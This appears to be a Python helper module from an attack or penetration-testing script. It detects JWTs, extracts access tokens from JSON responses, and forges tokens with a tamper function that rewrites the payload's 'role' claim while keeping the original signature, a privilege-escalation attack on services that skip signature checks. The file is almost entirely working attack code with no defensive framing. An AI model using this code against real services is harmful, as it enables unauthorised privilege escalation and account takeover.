import base64
import json
from typing import Optional

def is_valid_base64url(s: str) -> bool:
    try:
        rem = len(s) % 4
        if rem == 2:
            s += "=="
        elif rem == 3:
            s += "="
        elif rem == 1:
            return False
        base64.urlsafe_b64decode(s.encode('utf-8'))
        return True
    except Exception:
        return False

def looks_like_jwt(candidate: str) -> bool:
    if not isinstance(candidate, str):
        return False
    parts = candidate.split('.')
    if len(parts) != 3:
        return False
    return all(is_valid_base64url(p) for p in parts[:2])

def extract_token_from_json(j: dict) -> Optional[str]:
    if not isinstance(j, dict):
        return None
    for k in ("access_token", "token", "jwt", "accessToken"):
        v = j.get(k)
        if isinstance(v, str) and looks_like_jwt(v):
            return v
    data = j.get("data")
    if isinstance(data, dict):
        for k in ("token", "access_token", "jwt"):
            v = data.get(k)
            if isinstance(v, str) and looks_like_jwt(v):
                return v
    for v in j.values():
        if isinstance(v, str) and looks_like_jwt(v):
            return v
    return None

def tamper_jwt_change_role(original_jwt: str, new_role: str) -> Optional[str]:
    try:
        header_b64, payload_b64, signature = original_jwt.split('.')
        rem = len(payload_b64) % 4
        if rem == 2:
            payload_b64 += "=="
        elif rem == 3:
            payload_b64 += "="
        payload_bytes = base64.urlsafe_b64decode(payload_b64.encode('utf-8'))
        payload = json.loads(payload_bytes)
        payload['role'] = new_role
        new_payload_b = json.dumps(payload, separators=(",", ":")).encode('utf-8')
        new_payload_b64 = base64.urlsafe_b64encode(new_payload_b).decode('utf-8').rstrip("=")
        tampered = ".".join([header_b64, new_payload_b64, signature])
        return tampered
    except Exception:
        return None
